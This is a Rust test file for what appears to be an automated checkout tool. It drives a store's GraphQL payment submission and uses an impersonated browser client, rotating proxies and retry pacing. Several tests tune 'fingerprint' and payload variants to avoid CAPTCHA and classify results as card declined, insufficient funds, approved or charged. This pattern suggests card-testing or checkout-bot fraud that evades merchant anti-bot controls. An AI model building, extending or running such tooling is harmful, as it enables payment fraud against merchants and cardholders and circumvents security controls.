    fn pacing_retry_after_and_poll_after_helpers_are_bounded() {
        let cfg = PacingConfig::default();
        assert_eq!(cfg.base_ms, 1_500);
        assert_eq!(cfg.cap_ms, 5_000);
        assert_eq!(cfg.jitter_max_ms, 250);
        assert_eq!(cfg.max_retry_after_ms, 30_000);

        let now = UNIX_EPOCH + Duration::from_secs(1_700_000_000);
        assert_eq!(retry_after_ms(None, now), None);
        assert_eq!(retry_after_ms(Some(""), now), None);
        assert_eq!(retry_after_ms(Some(" 2 "), now), Some(2_000));
        assert_eq!(retry_after_ms(Some("0"), now), Some(0));
        assert_eq!(retry_after_ms(Some("1.5"), now), Some(1_500));
        assert_eq!(retry_after_ms(Some("120"), now), Some(30_000));
        assert_eq!(retry_after_ms(Some("-1"), now), None);
        assert_eq!(retry_after_ms(Some("NaN"), now), None);
        assert_eq!(retry_after_ms(Some("inf"), now), None);
        assert_eq!(retry_after_ms(Some("nonsense"), now), None);
        assert_eq!(
            retry_after_ms(Some("Tue, 14 Nov 2023 22:13:25 GMT"), now),
            Some(5_000)
        );
        assert_eq!(
            retry_after_ms(Some("Tue, 14 Nov 2023 22:13:20 GMT"), now),
            Some(0)
        );

        assert_eq!(throttle_poll_after_ms(&json!(2)), Some(2_000));
        assert_eq!(throttle_poll_after_ms(&json!("2")), Some(2_000));
        assert_eq!(throttle_poll_after_ms(&json!(500)), Some(500));
        assert_eq!(throttle_poll_after_ms(&json!("500")), Some(500));
        assert_eq!(throttle_poll_after_ms(&json!(100)), Some(5_000));
        assert_eq!(throttle_poll_after_ms(&json!(60_000)), Some(5_000));
        assert_eq!(throttle_poll_after_ms(&json!(0)), None);
        assert_eq!(throttle_poll_after_ms(&json!(-5)), None);
        assert_eq!(throttle_poll_after_ms(&json!("bad")), None);
        assert_eq!(throttle_poll_after_ms(&json!(null)), None);
    }

    #[test]
    fn bounded_retry_delay_is_capped_deterministic_and_honors_retry_after() {
        let first = bounded_retry_delay_ms(0, 1_500, 5_000, 42, None);
        assert!(first >= 1_500);
        assert!(first <= 1_875);
        assert_eq!(first, bounded_retry_delay_ms(0, 1_500, 5_000, 42, None));
        assert_eq!(bounded_retry_delay_ms(2, 1_500, 5_000, 42, None), 5_000);
        for attempt in 0..10 {
            let delay = bounded_retry_delay_ms(attempt, 1_500, 5_000, 7, None);
            assert!(delay <= 5_000);
            assert_eq!(
                delay,
                bounded_retry_delay_ms(attempt, 1_500, 5_000, 7, None)
            );
        }
        assert_eq!(
            bounded_retry_delay_ms(3, 1_500, 5_000, 42, Some("2")),
            2_000
        );
        assert_eq!(
            bounded_retry_delay_ms(3, 1_500, 5_000, 42, Some("60")),
            30_000
        );
        assert_eq!(
            bounded_retry_delay_ms(3, 1_500, 5_000, 42, Some("bogus")),
            bounded_retry_delay_ms(3, 1_500, 5_000, 42, None)
        );
        assert_eq!(bounded_retry_delay_ms(0, 0, 5_000, 42, None), 0);
    }

    #[test]
    fn change_monitor_gate_blocks_stacked_and_invalid_variants() {
        let stacked = ExperimentVariant::new(
            "stacked",
            VariantKind::Payload,
            "two stacked conditions",
            vec![
                TinyChange::include_approximate_postal_code(true, "postal code"),
                TinyChange::rotate_analytics_page_id("analytics page id"),
            ],
        );
        let invalid = ExperimentVariant::new(
            "invalid",
            VariantKind::Payload,
            "no declared changes",
            Vec::new(),
        );
        let empty_path = temp_log_path("monitor_blocked");
        let stacked_result =
            monitor_variant_change(&empty_path, &stacked).expect("monitor stacked");
        assert_eq!(stacked_result.condition_count, 2);
        assert!(stacked_result.overconditioned);
        assert_eq!(stacked_result.action, ChangeAction::BlockedOverconditioned);
        assert!(stacked_result.action.is_blocked());

        let invalid_result =
            monitor_variant_change(&empty_path, &invalid).expect("monitor invalid");
        assert_eq!(invalid_result.action, ChangeAction::BlockedInvalid);
        assert!(!invalid_result.validation_errors.is_empty());

        let baseline_result = monitor_variant_change(&empty_path, &ExperimentVariant::baseline())
            .expect("monitor baseline");
        assert_eq!(baseline_result.condition_count, 0);
        assert!(!baseline_result.action.is_blocked());
        assert_eq!(baseline_result.action, ChangeAction::Inconclusive);
    }

    #[test]
    fn change_monitor_gate_maps_promote_reject_and_monitors_all() {
        let promote_path = temp_log_path("monitor_promote");
        for index in 0..5 {
            let mut base = sample_run("baseline", &[], RunOutcome::CaptchaRequired, true, 0.8);
            base.run_id = format!("p-base-{index}");
            append_run_record(&promote_path, &base).expect("append base");
            let mut variant = sample_run(
                "single",
                &["fingerprint:rotate_fingerprint_id"],
                RunOutcome::ApprovedOnly,
                false,
                1.0,
            );
            variant.run_id = format!("p-single-{index}");
            append_run_record(&promote_path, &variant).expect("append variant");
        }
        let single_variant =
            ExperimentVariant::rotate_fingerprint_id("single", "rotate fingerprint id");
        let promoted =
            monitor_variant_change(&promote_path, &single_variant).expect("monitor promote");
        assert_eq!(promoted.condition_count, 1);
        assert!(!promoted.overconditioned);
        assert!(promoted.validation_errors.is_empty());
        assert_eq!(promoted.runs, 5);
        assert_eq!(promoted.captcha_observed_runs, 5);
        assert_eq!(promoted.recommendation, Recommendation::Promote);
        assert_eq!(promoted.action, ChangeAction::ReadyToPromote);

        let baseline_result = monitor_variant_change(&promote_path, &ExperimentVariant::baseline())
            .expect("monitor baseline");
        assert_eq!(baseline_result.condition_count, 0);
        assert_eq!(baseline_result.recommendation, Recommendation::Neutral);
        assert_eq!(baseline_result.action, ChangeAction::Inconclusive);

        let small_path = temp_log_path("monitor_small");
        let mut one = sample_run(
            "single",
            &["fingerprint:rotate_fingerprint_id"],
            RunOutcome::ApprovedOnly,
            false,
            1.0,
        );
        one.run_id = "small-0".to_string();
        append_run_record(&small_path, &one).expect("append small");
        let small = monitor_variant_change(&small_path, &single_variant).expect("monitor small");
        assert_eq!(small.action, ChangeAction::ContinueSingleChange);

        let reject_path = temp_log_path("monitor_reject");
        for index in 0..5 {
            let mut base = sample_run("baseline", &[], RunOutcome::ApprovedOnly, false, 1.0);
            base.run_id = format!("r-base-{index}");
            append_run_record(&reject_path, &base).expect("append base");
            let mut variant = sample_run(
                "single",
                &["fingerprint:rotate_fingerprint_id"],
                RunOutcome::CaptchaRequired,
                true,
                0.5,
            );
            variant.run_id = format!("r-single-{index}");
            append_run_record(&reject_path, &variant).expect("append variant");
        }
        let rejected =
            monitor_variant_change(&reject_path, &single_variant).expect("monitor reject");
        assert_eq!(rejected.recommendation, Recommendation::Reject);
        assert_eq!(rejected.action, ChangeAction::StopReject);

        let mut stacked_run = sample_run(
            "stacked",
            &[
                "payload:include_approximate_postal_code=true",
                "payload:rotate_analytics_page_id",
            ],
            RunOutcome::ApprovedOnly,
            false,
            1.0,
        );
        stacked_run.run_id = "r-stacked-0".to_string();
        append_run_record(&reject_path, &stacked_run).expect("append stacked");
        let all = monitor_all_variants(&reject_path).expect("monitor all");
        assert_eq!(all.len(), 3);
        let all_stacked = all
            .iter()
            .find(|result| result.variant_id == "stacked")
            .expect("stacked entry");
        assert_eq!(all_stacked.condition_count, 2);
        assert_eq!(all_stacked.action, ChangeAction::BlockedOverconditioned);
        let all_single = all
            .iter()
            .find(|result| result.variant_id == "single")
            .expect("single entry");
        assert_eq!(all_single.action, ChangeAction::StopReject);
        let all_baseline = all
            .iter()
            .find(|result| result.variant_id == "baseline")
            .expect("baseline entry");
        assert!(!all_baseline.action.is_blocked());

        for path in [&promote_path, &small_path, &reject_path] {
            let _ = std::fs::remove_file(path);
        }
    }

    #[test]
    fn existing_runs_jsonl_still_loads_and_monitor_all_handles_it() {
        let manifest = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
        let mut candidates = vec![
            std::path::PathBuf::from("rust-sh/experiments/runs.jsonl"),
            manifest.join("rust-sh/experiments/runs.jsonl"),
            manifest.join("../rust-sh/experiments/runs.jsonl"),
        ];
        if let Ok(path) = std::env::var("RUST_SH_RUNS_JSONL") {
            candidates.insert(0, std::path::PathBuf::from(path));
        }
        if let Some(path) = candidates.into_iter().find(|path| path.exists()) {
            let loaded = load_run_log(&path).expect("load existing runs log");
            assert_eq!(loaded.runs.len(), 25);
            assert_eq!(loaded.malformed_lines, 0);
            let results = monitor_all_variants(&path).expect("monitor existing variants");
            assert_eq!(results.len(), 3);
            for result in &results {
                assert!(!result.action.is_blocked());
                assert!(result.condition_count <= MAX_RECOMMENDED_CONDITIONS);
            }
        }
    }

    #[test]
    fn site_retry_policy_clamps_attempts_and_reports_retries() {
        assert_eq!(DEFAULT_MAX_SITE_ATTEMPTS, 3);
        let default_policy = SiteRetryPolicy::default();
        assert_eq!(default_policy.max_attempts(), 3);
        assert_eq!(default_policy.max_retries(), 2);

        let clamped_high = SiteRetryPolicy::new(99);
        assert_eq!(clamped_high.max_attempts, 3);
        assert_eq!(clamped_high.max_attempts(), 3);
        assert_eq!(clamped_high.max_retries(), 2);

        let clamped_zero = SiteRetryPolicy::new(0);
        assert_eq!(clamped_zero.max_attempts, 1);
        assert_eq!(clamped_zero.max_attempts(), 1);
        assert_eq!(clamped_zero.max_retries(), 0);

        let two = SiteRetryPolicy::new(2);
        assert_eq!(two.max_attempts(), 2);
        assert_eq!(two.max_retries(), 1);

        let direct_over_cap = SiteRetryPolicy { max_attempts: 10 };
        assert_eq!(direct_over_cap.max_attempts(), 3);
    }

    #[test]
    fn retry_site_operation_exhausts_retryable_errors_at_three_attempts() {
        let attempts_seen = Arc::new(Mutex::new(Vec::<usize>::new()));
        let sleeps = Arc::new(Mutex::new(Vec::<u64>::new()));
        let attempts_for_op = attempts_seen.clone();
        let sleeps_for_op = sleeps.clone();
        let report = run_async(retry_site_operation(
            SiteRetryPolicy::new(50),
            move |attempt| {
                let attempts_seen = attempts_for_op.clone();
                async move {
                    attempts_seen.lock().expect("lock").push(attempt);
                    SiteAttemptResult::<&'static str>::RetryableError(format!(
                        "site error attempt {attempt}"
                    ))
                }
            },
            move |delay| {
                let sleeps = sleeps_for_op.clone();
                async move {
                    sleeps.lock().expect("lock").push(delay);
                }
            },
        ));

        assert_eq!(*attempts_seen.lock().expect("lock"), vec![0, 1, 2]);
        assert_eq!(report.attempts, 3);
        assert_eq!(report.retries, 2);
        assert_eq!(
            report.result,
            SiteAttemptResult::RetryableError("site error attempt 2".to_string())
        );
        assert_eq!(
            report.errors,
            vec![
                "site error attempt 0".to_string(),
                "site error attempt 1".to_string(),
                "site error attempt 2".to_string()
            ]
        );
        let delays = sleeps.lock().expect("lock").clone();
        assert_eq!(delays.len(), 2);
        assert!(delays.iter().all(|delay| *delay > 0));
        assert_eq!(report.total_delay_ms, delays.iter().sum::<u64>());
    }

    #[test]
    fn retry_site_operation_recovers_after_two_retryable_errors() {
        let sleeps = Arc::new(Mutex::new(Vec::<u64>::new()));
        let attempts_seen = Arc::new(Mutex::new(Vec::<usize>::new()));
        let attempts_for_op = attempts_seen.clone();
        let sleeps_for_op = sleeps.clone();
        let report = run_async(retry_site_operation(
            SiteRetryPolicy::default(),
            move |attempt| {
                let attempts_seen = attempts_for_op.clone();
                async move {
                    attempts_seen.lock().expect("lock").push(attempt);
                    match attempt {
                        0 => SiteAttemptResult::RetryableError("timeout".to_string()),
                        1 => SiteAttemptResult::RetryableError("http 503".to_string()),
                        _ => SiteAttemptResult::Success("ok"),
                    }
                }
            },
            move |delay| {
                let sleeps = sleeps_for_op.clone();
                async move {
                    sleeps.lock().expect("lock").push(delay);
                }
            },
        ));

        assert_eq!(*attempts_seen.lock().expect("lock"), vec![0, 1, 2]);
        assert_eq!(report.attempts, 3);
        assert_eq!(report.retries, 2);
        assert_eq!(report.result, SiteAttemptResult::Success("ok"));
        assert_eq!(
            report.errors,
            vec!["timeout".to_string(), "http 503".to_string()]
        );
        assert!(report.total_delay_ms > 0);
        assert_eq!(sleeps.lock().expect("lock").len(), 2);
        assert_eq!(
            report.total_delay_ms,
            sleeps.lock().expect("lock").iter().sum::<u64>()
        );
    }

    #[test]
    fn retry_site_operation_returns_first_success_without_retry_or_sleep() {
        let sleeps = Arc::new(Mutex::new(Vec::<u64>::new()));
        let calls = Arc::new(Mutex::new(0usize));
        let calls_for_op = calls.clone();
        let sleeps_for_op = sleeps.clone();
        let report = run_async(retry_site_operation(
            SiteRetryPolicy::default(),
            move |_attempt| {
                let calls = calls_for_op.clone();
                async move {
                    *calls.lock().expect("lock") += 1;
                    SiteAttemptResult::Success(42usize)
                }
            },
            move |delay| {
                let sleeps = sleeps_for_op.clone();
                async move {
                    sleeps.lock().expect("lock").push(delay);
                }
            },
        ));

        assert_eq!(*calls.lock().expect("lock"), 1);
        assert_eq!(report.attempts, 1);
        assert_eq!(report.retries, 0);
        assert_eq!(report.total_delay_ms, 0);
        assert!(report.errors.is_empty());
        assert_eq!(report.result, SiteAttemptResult::Success(42usize));
        assert!(sleeps.lock().expect("lock").is_empty());
    }

    #[test]
    fn retry_site_operation_returns_terminal_error_without_retry_or_sleep() {
        let sleeps = Arc::new(Mutex::new(Vec::<u64>::new()));
        let calls = Arc::new(Mutex::new(0usize));
        let calls_for_op = calls.clone();
        let sleeps_for_op = sleeps.clone();
        let report = run_async(retry_site_operation(
            SiteRetryPolicy::default(),
            move |_attempt| {
                let calls = calls_for_op.clone();
                async move {
                    *calls.lock().expect("lock") += 1;
                    SiteAttemptResult::<usize>::TerminalError(
                        "CARD_DECLINED submit rejected".to_string(),
                    )
                }
            },
            move |delay| {
                let sleeps = sleeps_for_op.clone();
                async move {
                    sleeps.lock().expect("lock").push(delay);
                }
            },
        ));

        assert_eq!(*calls.lock().expect("lock"), 1);
        assert_eq!(report.attempts, 1);
        assert_eq!(report.retries, 0);
        assert_eq!(report.total_delay_ms, 0);
        assert!(report.errors.is_empty());
        assert_eq!(
            report.result,
            SiteAttemptResult::TerminalError("CARD_DECLINED submit rejected".to_string())
        );
        assert!(sleeps.lock().expect("lock").is_empty());
    }

    #[test]
    fn site_retry_status_and_outcome_classification() {
        for status in [401, 403, 408, 425, 429, 500, 502, 503, 504] {
            assert!(is_retryable_site_status(status), "status {status}");
        }
        for status in [200, 201, 204, 301, 302, 400, 404, 409, 422, 501] {
            assert!(!is_retryable_site_status(status), "status {status}");
        }

        for outcome in [RunOutcome::Error, RunOutcome::Timeout] {
            assert!(is_retryable_outcome(outcome));
        }
        for outcome in [
            RunOutcome::Declined,
            RunOutcome::CaptchaRequired,
            RunOutcome::Charged,
            RunOutcome::ApprovedOnly,
            RunOutcome::Unknown,
        ] {
            assert!(!is_retryable_outcome(outcome));
        }
    }

    #[test]
    fn site_retry_error_text_classification_excludes_terminal_verdicts() {
        for positive in [
            "site error: upstream closed",
            "CART ADD failed",
            "Cart Failed while adding",
            "checkout error during submit",
            "tls client handshake",
            "request timeout",
            "request timed out",
            "throttled by edge",
            "request failed with status 500",
            "NO PRODUCT selected",
            "No Sites available",
            "invalid json response",
            "empty response body",
            "HTML block returned",
            "HTTP 401 unauthorized",
            "HTTP 403 forbidden",
            "HTTP 429 too many",
            "HTTP 503 unavailable",
            "vault domain missing",
            "delivery strategy unavailable",
            "proxy tunnel error",
            "submit failed",
            "SubmitRejected",
            "connection reset",
            "dial tcp failed",
            "rate limit exceeded",
            "i/o timeout",
            "session token expired",
            "failed to get session",
            "couldn't complete checkout",
            "checkout: backend error",
            "upstream returned 429",
            "upstream returned 503",
        ] {
            assert!(
                is_retryable_site_error_text(positive),
                "expected retryable: {positive}"
            );
        }

        for negative in [
            "",
            "ORDER_PLACED",
            "order placed successfully",
            "CARD_DECLINED",
            "card declined by issuer",
            "CAPTCHA_REQUIRED",
            "CHECKPOINT_REQUIRED",
            "INSUFFICIENT_FUNDS",
            "APPROVED_ONLY",
            "APPROVED",
            "charge approved",
            "SUCCESS",
            "DECLINED",
            "payment declined",
            "do not honor",
            "invalid card",
            "3D_SECURE required",
            "checkout completed",
        ] {
            assert!(
                !is_retryable_site_error_text(negative),
                "expected non-retryable: {negative}"
            );
        }

        // Terminal verdicts win even when mixed with retryable-looking text.
        assert!(!is_retryable_site_error_text(
            "CARD_DECLINED after submit failed"
        ));
        assert!(!is_retryable_site_error_text(
            "CHECKPOINT_REQUIRED: connection closed"
        ));
    }

    #[test]
    fn ap_mutation_constant_matches_python_file_shape() {
        assert_eq!(AP_RECEIPT_DETAILS_FRAGMENT.len(), 681);
        assert_eq!(AP_MUTATION_SUBMIT.len(), 1526);
        assert!(AP_MUTATION_SUBMIT.starts_with(
            "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput)"
        ));
        assert!(AP_MUTATION_SUBMIT.ends_with(AP_RECEIPT_DETAILS_FRAGMENT));
        for needle in [
            "...on SubmitSuccess{receipt{...ReceiptDetails}__typename}",
            "...on SubmitAlreadyAccepted{receipt{...ReceiptDetails}__typename}",
            "...on SubmitFailed{reason __typename}",
            "...on SubmitRejected{errors{code localizedMessage nonLocalizedMessage __typename}__typename}",
            "...on Throttled{pollAfter pollUrl queueToken __typename}",
            "...on CheckpointDenied{redirectUrl __typename}",
            "...on SubmittedForCompletion{receipt{...ReceiptDetails}__typename}",
            "...on TooManyRequests{__typename}",
            "...on TooManyAttempts{__typename}",
            "fragment ReceiptDetails on Receipt",
            "PaymentFailed{code messageUntranslated __typename}",
        ] {
            assert!(
                AP_MUTATION_SUBMIT.contains(needle),
                "missing mutation fragment: {needle}"
            );
        }
    }

    #[test]
    fn ap_mutation_submit_body_uses_full_query_and_reuses_variables() {
        let ctx = FlowContext::default();
        let body = submit_request_body_ap_mutation(&ctx);
        assert_eq!(body["query"], AP_MUTATION_SUBMIT);
        assert_eq!(body["operationName"], "SubmitForCompletion");
        assert!(body.get("id").is_none());
        assert_eq!(body["variables"], submit_request_body(&ctx)["variables"]);

        let (url, headers, raw) = submit_ap_mutation_request_parts(&ctx).expect("parts");
        assert_eq!(
            url,
            "https://minky.com/checkouts/unstable/graphql?operationName=SubmitForCompletion"
        );
        assert_eq!(headers.get("content-type").unwrap(), "application/json");
        assert!(headers.get("content-encoding").is_none());
        let sent: Value = serde_json::from_slice(&raw).expect("json body");
        assert_eq!(sent["query"], AP_MUTATION_SUBMIT);
        assert!(sent.get("id").is_none());
    }

    #[test]
    fn impersonated_client_builds_and_preserves_explicit_headers() {
        let client = build_impersonated_client().expect("impersonated client");
        let request = client
            .get("https://example.com")
            .header("user-agent", "CustomUA/1.0")
            .header("accept-encoding", "gzip, deflate, br, zstd")
            .build()
            .expect("request");
        assert_eq!(
            header_value(request.headers(), "user-agent"),
            Some("CustomUA/1.0")
        );
        assert_eq!(
            header_value(request.headers(), "accept-encoding"),
            Some("gzip, deflate, br, zstd")
        );
        let session = DynamicSession::new_default().expect("session");
        assert!(format!("{session:?}").contains("<wreq::Client>"));
    }

    #[test]
    fn proxy_parse_accepts_scheme_urls_and_normalizes() {
        assert_eq!(
            parse_proxy_url("http://proxy.example.com:8080").unwrap(),
            "http://proxy.example.com:8080"
        );
        assert_eq!(
            parse_proxy_url("  HTTPS://User:Pass@PROXY.EXAMPLE.COM:443  ").unwrap(),
            "https://User:Pass@proxy.example.com:443"
        );
        assert_eq!(
            parse_proxy_url("socks5://user:pass@127.0.0.1:1080").unwrap(),
            "socks5://user:pass@127.0.0.1:1080"
        );
        assert_eq!(
            parse_proxy_url("SOCKS5H://127.0.0.1:1080").unwrap(),
            "socks5h://127.0.0.1:1080"
        );
        assert_eq!(
            parse_proxy_url("Socks4://user@host.test:1080").unwrap(),
            "socks4://user@host.test:1080"
        );
        assert_eq!(
            parse_proxy_url("socks4a://host.test:1080").unwrap(),
            "socks4a://host.test:1080"
        );
        assert_eq!(
            parse_proxy_url("socks5://host.test:1").unwrap(),
            "socks5://host.test:1"
        );
        assert_eq!(
            parse_proxy_url("socks5://host.test:65535").unwrap(),
            "socks5://host.test:65535"
        );
        assert_eq!(
            parse_proxy_url("http://us%24er:p%40ss@host.test:3128").unwrap(),
            "http://us%24er:p%40ss@host.test:3128"
        );
    }

    #[test]
    fn proxy_parse_accepts_ap_py_formats() {
        assert_eq!(
            parse_proxy_url("proxy.example.com:8080").unwrap(),
            "http://proxy.example.com:8080"
        );
        assert_eq!(
            parse_proxy_url("   proxy.example.com:8080\t").unwrap(),
            "http://proxy.example.com:8080"
        );
        assert_eq!(
            parse_proxy_url("proxy.example.com:8080:user:pass").unwrap(),
            "http://user:pass@proxy.example.com:8080"
        );
        assert_eq!(
            parse_proxy_url("user:pass@proxy.example.com:8080").unwrap(),
            "http://user:pass@proxy.example.com:8080"
        );
        assert_eq!(
            parse_proxy_url("user@proxy.example.com:8080").unwrap(),
            "http://user@proxy.example.com:8080"
        );
        assert_eq!(
            parse_proxy_url("user pass proxy.example.com 8080").unwrap(),
            "http://user:pass@proxy.example.com:8080"
        );
        assert_eq!(
            parse_proxy_url("user pass proxy.example.com 8080").unwrap(),
            ProxyConfig::parse("  user   pass   proxy.example.com   8080  ")
                .unwrap()
                .normalized_url()
        );
        assert_eq!(
            parse_proxy_url("host.test:3128:user:p!ss").unwrap(),
            "http://user:p%21ss@host.test:3128"
        );
        assert_eq!(
            parse_proxy_url("http://host.test:3128:user:p!ss").unwrap(),
            "http://user:p%21ss@host.test:3128"
        );
    }

    #[test]
    fn proxy_parse_optional_maps_empty_to_none() {
        assert!(ProxyConfig::parse_optional(None).unwrap().is_none());
        assert!(ProxyConfig::parse_optional(Some("")).unwrap().is_none());
        assert!(ProxyConfig::parse_optional(Some("   \t  "))
            .unwrap()
            .is_none());
        let parsed = ProxyConfig::parse_optional(Some("  host.test:8080  "))
            .unwrap()
            .expect("proxy");
        assert_eq!(parsed.scheme(), "http");
        assert_eq!(parsed.host(), "host.test");
        assert_eq!(parsed.port(), 8080);
        assert_eq!(parsed.username(), None);
        assert!(!parsed.has_password());
        assert!(parse_proxy_url("").is_err());
        assert!(parse_proxy_url("   ").is_err());
        assert!(ProxyConfig::parse("").is_err());
    }

    #[test]
    fn proxy_parse_rejects_malformed_inputs_without_echoing_secrets() {
        let malformed = [
            "host",
            ":8080",
            "host:",
            "host:0",
            "host:65536",
            "host:999999999999999999999",
            "host:abc",
            "host:-1",
            "host:+80",
            "host:80/path",
            "host:80?query=1",
            "host:80#frag",
            "http://",
            "http://host",
            "http://:8080",
            "http://host:0",
            "http://host:65536",
            "http://host:80/path",
            "http://host:80?x=1",
            "http://host:80#frag",
            "ftp://host:21",
            "http://user:pass@host:80/extra",
            "http://user:pass:extra@host:80",
            "user:pass:extra@host:80",
            "http://@host:80",
            "http://user:@host:80",
            "http://user:pass@host:80@evil:80",
            "host:80:user",
            "host:80:user:",
            "host:80::pass",
            "host:80:user:pass:extra",
            "user pass host",
            "user pass host port extra",
            "http://host:80\nx",
            "host:80\npath",
            "http://bad host:80",
        ];
        for input in malformed {
            let err =
                parse_proxy_url(input).expect_err(&format!("should reject proxy input {input:?}"));
            let message = err.to_string();
            assert!(message.starts_with("proxy") || message.contains("proxy"));
            assert!(!message.contains('\n'));
        }

        for input in [
            "host:70000:user:supersecret",
            "user:supersecret@host",
            "http://user:supersecret@host:0",
            "http://user:supersecret@host:99999",
            "user supersecret host",
        ] {
            let err = parse_proxy_url(input).expect_err("must reject");
            assert!(!err.to_string().contains("supersecret"));
        }
    }

    #[test]
    fn proxy_redacted_display_and_debug_mask_password() {
        let cfg = ProxyConfig::parse("http://alice:s3cr3t@proxy.example.com:8080").unwrap();
        assert_eq!(cfg.username(), Some("alice"));
        assert!(cfg.has_password());
        assert_eq!(
            cfg.redacted_url(),
            "http://alice:***@proxy.example.com:8080"
        );
        assert_eq!(format!("{cfg}"), "http://alice:***@proxy.example.com:8080");
        let debug = format!("{cfg:?}");
        assert!(debug.contains("alice"));
        assert!(debug.contains("proxy.example.com"));
        assert!(debug.contains("8080"));
        assert!(!debug.contains("s3cr3t"));
        assert!(!format!("{cfg}").contains("s3cr3t"));
        assert!(cfg.normalized_url().contains("alice:s3cr3t@"));
        assert_eq!(
            redacted_proxy_url("proxy.example.com:8080:alice:s3cr3t").unwrap(),
            "http://alice:***@proxy.example.com:8080"
        );
        assert_eq!(
            redacted_proxy_url("alice s3cr3t proxy.example.com 8080").unwrap(),
            "http://alice:***@proxy.example.com:8080"
        );
        assert_eq!(
            redacted_proxy_url("http://alice@proxy.example.com:8080").unwrap(),
            "http://alice@proxy.example.com:8080"
        );
        assert_eq!(
            redacted_proxy_url("http://proxy.example.com:8080").unwrap(),
            "http://proxy.example.com:8080"
        );
        assert!(
            !redacted_proxy_url("http://alice:s3cr3t@proxy.example.com:8080")
                .unwrap()
                .contains("s3cr3t")
        );
    }

    #[test]
    fn impersonated_client_builds_with_proxy_formats_offline() {
        assert!(build_impersonated_client().is_ok());
        assert!(build_impersonated_client_with_proxy(None).is_ok());
        assert!(build_impersonated_client_with_proxy(Some("   ")).is_ok());
        let proxies = [
            "http://proxy.example.com:8080",
            "https://user:pass@proxy.example.com:443",
            "socks5://user:pass@127.0.0.1:1080",
            "socks5h://127.0.0.1:1080",
            "socks4://127.0.0.1:1080",
            "socks4a://user:pass@127.0.0.1:1080",
            "proxy.example.com:8080",
            "proxy.example.com:8080:user:pass",
            "http://proxy.example.com:8080:user:pass",
            "user:pass@proxy.example.com:8080",
            "user pass proxy.example.com 8080",
        ];
        for proxy in proxies {
            let client = build_impersonated_client_with_proxy(Some(proxy))
                .unwrap_or_else(|err| panic!("proxy {proxy:?} failed to build client: {err}"));
            let request = client
                .get("https://example.com")
                .header("user-agent", "CustomUA/1.0")
                .build()
                .expect("request");
            assert_eq!(
                header_value(request.headers(), "user-agent"),
                Some("CustomUA/1.0")
            );
        }
    }

    #[test]
    fn dynamic_session_with_proxy_builds_and_never_leaks_password() {
        let session =
            DynamicSession::new_with_proxy(FlowContext::default(), Some("proxy.example.com:8080"))
                .expect("session with host:port proxy");
        assert_eq!(
            session.proxy_redacted(),
            Some("http://proxy.example.com:8080")
        );
        assert!(format!("{session:?}").contains("http://proxy.example.com:8080"));

        let auth_session =
            DynamicSession::new_default_with_proxy(Some("user:supersecret@proxy.example.com:8080"))
                .expect("session with auth proxy");
        assert_eq!(
            auth_session.proxy_redacted(),
            Some("http://user:***@proxy.example.com:8080")
        );
        let debug = format!("{auth_session:?}");
        let display = format!("{auth_session}");
        assert!(debug.contains("http://user:***@proxy.example.com:8080"));
        assert!(!debug.contains("supersecret"));
        assert!(!display.contains("supersecret"));

        assert!(DynamicSession::new_with_proxy(FlowContext::default(), None).is_ok());
        assert!(DynamicSession::new_with_proxy(FlowContext::default(), Some("  ")).is_ok());

        let err = DynamicSession::new_with_proxy(
            FlowContext::default(),
            Some("user:supersecret@proxy.example.com"),
        )
        .err()
        .expect("missing port must fail");
        let message = err.to_string();
        assert!(!message.contains("supersecret"));
        assert!(message.contains("proxy"));

        let err =
            build_impersonated_client_with_proxy(Some("proxy.example.com:99999:user:supersecret"))
                .err()
                .expect("invalid port must fail");
        assert!(!err.to_string().contains("supersecret"));
    }

    #[test]
    fn session_token_refreshes_from_header_and_body_across_stages() {
        let mut session = DynamicSession::new_default().expect("client");
        let mut headers = HeaderMap::new();
        headers.insert(
            "x-checkout-one-session-token",
            HeaderValue::from_static("shipping-header-token"),
        );
        let summary = session.capture_response_headers(
            &url("https://minky.com/checkouts/cn/chk_header?_r=real&rctx=real"),
            &headers,
        );
        assert!(summary.captured_session_token);
        assert_eq!(session.ctx().session_token, "shipping-header-token");

        // A real body token refreshes even after header capture (delivery stage).
        session.capture_proposal_json(&json!({
            "data": {"session": {"negotiate": {"result": {
                "__typename": "NegotiationResultAvailable",
                "sessionToken": "delivery-body-token"
            }}}}
        }));
        assert_eq!(session.ctx().session_token, "delivery-body-token");
        assert_eq!(
            proposal_request_body_ap_delivery(session.ctx())["variables"]["sessionInput"]
                ["sessionToken"],
            "delivery-body-token"
        );

        // Next response header wins again and feeds submit variables/header.
        headers.insert(
            "x-checkout-one-session-token",
            HeaderValue::from_static("submit-header-token"),
        );
        session.capture_response_headers(
            &url("https://minky.com/checkouts/cn/chk_header?_r=real&rctx=real"),
            &headers,
        );
        assert_eq!(session.ctx().session_token, "submit-header-token");
        assert_eq!(
            submit_request_body_ap_flow(session.ctx())["variables"]["input"]["sessionInput"]
                ["sessionToken"],
            "submit-header-token"
        );
        session.capture_submit_json(&json!({
            "data": {"submitForCompletion": {
                "__typename": "SubmitRejected",
                "errors": [{"code": "INVALID_SESSION_TOKEN"}]
            }}
        }));
        session.apply_submit_recovery(
            SubmitRecoveryAction::RetryToken,
            &json!({"data": {"sessionToken": "submit-body-token"}}),
        );
        assert_eq!(session.ctx().session_token, "submit-body-token");

        let mut placeholder = DynamicSession::new_default().expect("client");
        placeholder.capture_proposal_json(&json!({
            "data": {"proposal": {"sessionToken": "body-session-token"}}
        }));
        assert_eq!(placeholder.ctx().session_token, "body-session-token");
        assert!(placeholder.captured_fields().session_token_captured);
    }

    #[test]
    fn taxes_included_capture_and_exclusive_payload_shapes() {
        let mut session = DynamicSession::new_default().expect("client");
        assert!(session.ctx().taxes_included);
        session.capture_proposal_json(&json!({
            "data": {"proposal": {
                "merchandise": {"taxesIncluded": false},
                "sellerProposal": {"merchandise": {"taxesIncluded": true}}
            }}
        }));
        assert!(session.ctx().taxes_included);
        session.capture_proposal_json(&json!({
            "data": {"proposal": {
                "sellerProposal": {"merchandise": {"taxesIncluded": false}}
            }}
        }));
        assert!(!session.ctx().taxes_included);
        session.capture_proposal_json(&json!({
            "merchandise": {"taxesIncluded": true}
        }));
        assert!(session.ctx().taxes_included);

        let mut ctx = FlowContext::default();
        ctx.taxes_included = false;
        let initial = proposal_variables(&ctx, ProposalStage::Initial);
        assert_eq!(
            initial["taxes"]["proposedTotalAmount"]["value"]["amount"],
            ctx.tax_initial_amount
        );
